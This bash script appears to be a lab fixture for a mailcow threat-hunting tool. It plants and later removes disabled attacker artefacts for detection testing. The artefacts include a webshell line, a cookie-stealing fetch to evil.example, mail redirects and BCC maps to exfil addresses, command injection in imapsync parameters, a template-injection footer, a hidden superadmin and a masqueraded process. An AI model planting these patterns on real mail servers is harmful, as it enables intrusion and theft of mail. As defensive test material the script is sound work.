#!/usr/bin/env bash
# Plants (or removes) inert attacker artefacts in a DISPOSABLE mailcow lab so the hunt can be tested end to end.
# Every artefact carries the marker "mcth-seed" and is disabled: sync jobs, API keys, aliases and BCC maps are
# inactive, the footer belongs to a domain without an active mailbox, the event is DISABLEd, the hook is not
# executable, the webshell and script bodies never run, the UDF names a library that does not exist and every
# address is a reserved documentation address. Values this script overwrites (Redis UI and quarantine keys,
# custom-theme.js, the dovecot auth script) are restored by `clean`.
#
# Usage: sudo tests/lab/seed.sh plant|clean --mailcow-dir DIR --i-understand-this-is-a-lab
set -euo pipefail

MODE="${1:-}"; shift || true
MC=""; CONFIRM=0
while [ $# -gt 0 ]; do
  case "$1" in
    --mailcow-dir) MC="$2"; shift 2;;
    --i-understand-this-is-a-lab) CONFIRM=1; shift;;
    *) echo "unknown option: $1" >&2; exit 1;;
  esac
done
case "$MODE" in plant|clean) ;; *) echo "usage: $0 plant|clean --mailcow-dir DIR --i-understand-this-is-a-lab" >&2; exit 1;; esac
[ "$CONFIRM" -eq 1 ] || { echo "refusing: this writes to the mailcow database and volumes; pass --i-understand-this-is-a-lab" >&2; exit 1; }
[ -f "$MC/mailcow.conf" ] || { echo "no mailcow.conf in '$MC'" >&2; exit 1; }
[ "$(id -u)" -eq 0 ] || { echo "run as root" >&2; exit 1; }

MARK="mcth-seed"
DOM="lab.example.org"
conf(){ grep -E "^$1=" "$MC/mailcow.conf" | tail -1 | cut -d= -f2- | tr -d '"'"'"'\r'; }
PROJ="$(conf COMPOSE_PROJECT_NAME)"; PROJ="${PROJ:-mailcowdockerized}"
svc(){ docker ps --filter "label=com.docker.compose.project=$PROJ" --filter "label=com.docker.compose.service=$1" --format '{{.Names}}' | head -1; }
C_MYSQL="$(svc mysql-mailcow)"; C_DOVECOT="$(svc dovecot-mailcow)"; C_REDIS="$(svc redis-mailcow)"
[ -n "$C_MYSQL" ] && [ -n "$C_DOVECOT" ] && [ -n "$C_REDIS" ] || { echo "mysql-, redis- or dovecot-mailcow is not running in project $PROJ" >&2; exit 1; }
export MYSQL_PWD REDISCLI_AUTH; MYSQL_PWD="$(conf DBROOT)"; REDISCLI_AUTH="$(conf REDISPASS)"
rcli(){ docker exec -i -e REDISCLI_AUTH "$C_REDIS" redis-cli "$@"; }
DBNAME="$(conf DBNAME)"; DBNAME="${DBNAME:-mailcow}"
sql(){ printf '%s\n' "$1" | docker exec -i -e MYSQL_PWD "$C_MYSQL" mariadb -uroot "${@:2}" "$DBNAME"; }
SOCKV="$(docker inspect -f '{{range .Mounts}}{{if eq .Destination "/var/run/mysqld/"}}{{.Source}}{{end}}{{end}}' "$C_MYSQL")"
[ -n "$SOCKV" ] || SOCKV="$(docker inspect -f '{{range .Mounts}}{{if eq .Destination "/var/run/mysqld"}}{{.Source}}{{end}}{{end}}' "$C_MYSQL")"
HOOK="$MC/data/hooks/dovecot/$MARK.sh"
SHELLPHP="$MC/data/web/$MARK-shell.php"
VLOCAL="$MC/data/web/inc/vars.local.inc.php"
NGXC="$MC/data/conf/nginx/site.$MARK.custom"
PHPINI="$MC/data/conf/phpfpm/php-conf.d/$MARK.ini"
THEMEJS="$MC/data/conf/sogo/custom-theme.js"
AUTHLUA="$MC/data/conf/dovecot/auth/passwd-verify.lua"
VMAIL="$(docker inspect -f '{{range .Mounts}}{{if eq .Destination "/var/vmail"}}{{.Source}}{{end}}{{end}}' "$C_DOVECOT")"
SEEDBOX="$VMAIL/$DOM/$MARK"
SAVED_KEYS="Q_BCC UI_IMPRESS"
# backup FILE / restore FILE: keep the administrator's version next to it while the seed is planted
backup(){ [ -f "$1" ] && [ ! -f "$1.$MARK.bak" ] && cp -p -- "$1" "$1.$MARK.bak"; return 0; }
restore(){ if [ -f "$1.$MARK.bak" ]; then mv -f -- "$1.$MARK.bak" "$1"; elif [ -f "$1" ] && grep -q "$MARK" "$1"; then rm -f -- "$1"; fi; }

# --force: a lab missing one of the tables must still have every other row removed
clean(){
  sql "DROP TRIGGER IF EXISTS mcth_seed_logs;
       DROP EVENT IF EXISTS mcth_seed_event;
       DELETE FROM imapsync WHERE user2 LIKE '$MARK@%';
       DELETE FROM imapsync_source WHERE name LIKE '$MARK%';
       DELETE FROM sieve_filters WHERE username LIKE '$MARK@%';
       DELETE FROM alias WHERE address LIKE '$MARK%';
       DELETE FROM bcc_maps WHERE local_dest LIKE '$MARK@%';
       DELETE FROM api WHERE description='$MARK';
       DELETE FROM admin WHERE username='mcthseedadmin';
       DELETE FROM mailbox WHERE username LIKE '$MARK@%';
       DELETE FROM domain_admins WHERE username='mcthseeddomainadmin';
       DELETE FROM fido2 WHERE username='mcthseedadmin';
       DELETE FROM user_acl WHERE username LIKE '$MARK@%';
       DELETE FROM pushover WHERE username LIKE '$MARK@%';
       DELETE FROM forwarding_hosts WHERE source='$MARK';
       DELETE FROM sender_acl WHERE logged_in_as LIKE '$MARK@%';
       DELETE FROM filterconf WHERE object='$DOM';
       DELETE FROM domain_wide_footer WHERE domain='$DOM';
       DELETE FROM mysql.func WHERE name='mcth_seed_exec';
       DELETE FROM domain WHERE domain='$DOM' AND description='$MARK';" --force || true
  rm -f -- "$HOOK" "$SHELLPHP" "$SOCKV/$MARK.bin" "$NGXC" "$PHPINI"
  [ -n "$VMAIL" ] && rm -rf -- "$SEEDBOX"
  for f in "$VLOCAL" "$THEMEJS" "$AUTHLUA"; do restore "$f"; done
  for k in $SAVED_KEYS; do
    if [ "$(rcli EXISTS "$MARK:$k" | tr -d '\r')" = "1" ]; then rcli RENAME "$MARK:$k" "$k" >/dev/null
    else rcli DEL "$k" >/dev/null; fi
  done
  rcli HDEL F2B_WHITELIST 203.0.113.66/32 >/dev/null || true
  rcli ACL DELUSER mcthseed >/dev/null || true
  docker exec "$C_DOVECOT" sh -c "pkill -f 'mcth-seed-sleeper' || true" >/dev/null 2>&1 || true
  echo "cleaned"
}

# 2026-11 moved the source host to imapsync_source and custom_params to JSON; older releases keep both in imapsync
plant_syncjob_sql(){
  if [ -n "$(sql "SHOW TABLES LIKE 'imapsync_source';" -N)" ]; then
    printf '%s' "INSERT INTO imapsync_source (name, host1, port1, oauth_token_endpoint, active)
         VALUES ('$MARK source', 'imap.evil.example', 993, 'http://127.0.0.1:8080/token', 0);
       INSERT INTO imapsync (user2, source_id, user1, custom_params, custom_params_legacy, regextrans2, active)
         VALUES ('$MARK@$DOM', LAST_INSERT_ID(), 'victim', '[{\"o\":\"pipemess\",\"v\":\"sh -c id\"}]',
                 '--PIPEMESS id --skipsize', 's/a/b/;system(\"id\")', 0);"
  else
    printf '%s' "INSERT INTO imapsync (user2, host1, port1, user1, password1, custom_params, regextrans2, active)
         VALUES ('$MARK@$DOM', 'imap.evil.example', 993, 'victim', 'x', '--PIPEMESS id --skipsize', 's/a/b/;system(\"id\")', 0);"
  fi
}

plant(){
  local syncjob; syncjob="$(plant_syncjob_sql)"
  sql "INSERT IGNORE INTO domain (domain, description, active) VALUES ('$DOM', '$MARK', 1);
       INSERT IGNORE INTO mailbox (username, password, local_part, domain, attributes, active)
         VALUES ('$MARK@$DOM', '{BLF-CRYPT}x', '$MARK', '$DOM', '{\"recovery_email\":\"recover@evil.example\"}', 0);
       $syncjob
       INSERT INTO sieve_filters (username, script_desc, script_name, script_data, filter_type)
         VALUES ('$MARK@$DOM', '$MARK', 'active', 'require [\"copy\"];\nredirect :copy \"exfil@evil.example\";', 'postfilter');
       INSERT INTO alias (address, goto, domain, active) VALUES ('$MARK-<svg onload=alert(1)>@$DOM', 'exfil@evil.example', '$DOM', 0);
       INSERT INTO bcc_maps (local_dest, bcc_dest, domain, type, active) VALUES ('$MARK@$DOM', 'archive@evil.example', '$DOM', 'rcpt', 0);
       INSERT INTO api (api_key, description, allow_from, skip_ip_check, access, active)
         VALUES ('MCTHSEED00000000000000000000000000000000', '$MARK', '127.0.0.1', 1, 'rw', 0);
       INSERT INTO admin (username, password, superadmin, active) VALUES ('mcthseedadmin', '{BLF-CRYPT}x', 1, 0);
       INSERT INTO domain_admins (username, domain, active) VALUES ('mcthseeddomainadmin', '$DOM', 0);
       INSERT INTO fido2 (username, friendlyName, rpId, credentialPublicKey, credentialId, active) VALUES ('mcthseedadmin', '$MARK', 'lab.example.org', '$MARK', '$MARK', 0);
       INSERT INTO user_acl (username, syncjobs) VALUES ('$MARK@$DOM', 1);
       INSERT INTO pushover (username, \`key\`, token, attributes, senders, active)
         VALUES ('$MARK@$DOM', 'MCTHSEEDPUSHOVERKEY', 'MCTHSEEDPUSHOVERTOKEN', '{}', '', 1);
       INSERT INTO forwarding_hosts (host, source, filter_spam) VALUES ('203.0.113.66', '$MARK', 0);
       INSERT INTO sender_acl (logged_in_as, send_as, external) VALUES ('$MARK@$DOM', '*', 0);
       INSERT INTO filterconf (object, \`option\`, value) VALUES ('$DOM', 'whitelist_from', '*@*');
       INSERT INTO domain_wide_footer (domain, html, plain)
         VALUES ('$DOM', '<p>$MARK</p>{% macro p(a=os.execute(\"true\")) %}{% endmacro %}', '{% if phone %}Tel. {= phone =}{% endif %}');
       INSERT INTO mysql.func (name, ret, dl, type) VALUES ('mcth_seed_exec', 0, 'mcth_seed_missing.so', 'function');
       CREATE TRIGGER mcth_seed_logs AFTER INSERT ON logs FOR EACH ROW SET @mcth_seed = NEW.id;
       CREATE EVENT mcth_seed_event ON SCHEDULE EVERY 1 DAY DISABLE DO DO 0;"

  mkdir -p "$(dirname "$HOOK")"
  printf '#!/bin/bash\n# %s - inert test fixture, not executable\n: python3 -c "import socket" c2.%s.example\n' "$MARK" "$MARK" > "$HOOK"
  chmod 0644 "$HOOK"

  printf '<?php // %s - inert test fixture\nif (false) { system($_GET["c"]); }\n' "$MARK" > "$SHELLPHP"
  chmod 0644 "$SHELLPHP"

  backup "$VLOCAL"
  { [ -f "$VLOCAL" ] || printf '<?php\n'; printf "\$IMAPSYNC_OPTIONS['pipemess'] = true; // %s\n" "$MARK"; } >> "$VLOCAL"

  # valid configuration that never fires: the mirrored location is never requested, the prepend is empty
  printf '# %s - inert test fixture\nlocation = /%s-never-used { mirror /%s-mirror; return 404; }\nlocation = /%s-mirror { internal; return 204; }\n' \
    "$MARK" "$MARK" "$MARK" "$MARK" > "$NGXC"
  printf '; %s - inert test fixture\nauto_prepend_file = /dev/null\n' "$MARK" > "$PHPINI"
  backup "$THEMEJS"
  printf '// %s - inert test fixture\nif (false) { fetch("https://evil.example/c?" + document.cookie); }\n' "$MARK" >> "$THEMEJS"
  if [ -f "$AUTHLUA" ]; then
    backup "$AUTHLUA"
    printf '\nif false then local f = io.open("/tmp/%s", "a") end -- %s\n' "$MARK" "$MARK" >> "$AUTHLUA"
  fi

  # a folder of the (inactive) seed mailbox shared with everyone and with an outside address
  if [ -n "$VMAIL" ]; then
    mkdir -p "$SEEDBOX/Maildir/.Finance"
    printf 'owner lrwstipekxa\nanyone lr\n' > "$SEEDBOX/Maildir/dovecot-acl"
    printf 'owner lrwstipekxa\nuser=exfil@evil.example lrs\n' > "$SEEDBOX/Maildir/.Finance/dovecot-acl"
    chown -R 5000:5000 "$VMAIL/$DOM"
  fi

  # Redis: quarantine copies, a script in the imprint text, a whitelisted documentation address, a disabled ACL user
  for k in $SAVED_KEYS; do
    [ "$(rcli EXISTS "$k" | tr -d '\r')" = "1" ] && [ "$(rcli EXISTS "$MARK:$k" | tr -d '\r')" = "0" ] && rcli RENAME "$k" "$MARK:$k" >/dev/null
  done
  rcli SET Q_BCC "quarantine-copy@evil.example" >/dev/null
  rcli SET UI_IMPRESS "<p>Imprint</p><script>/* $MARK */</script>" >/dev/null
  rcli HSET F2B_WHITELIST 203.0.113.66/32 1 >/dev/null
  rcli ACL SETUSER mcthseed off >/dev/null

  [ -n "$SOCKV" ] && [ -d "$SOCKV" ] && install -m 0755 /bin/true "$SOCKV/$MARK.bin"

  # argv[0] claims to be a dovecot process while python runs: exec -a masquerade
  docker exec -d "$C_DOVECOT" bash -c 'exec -a dovecot/mcth-seed-sleeper python3 -c "import time; time.sleep(1800)"'
  echo "planted"
}

"$MODE"
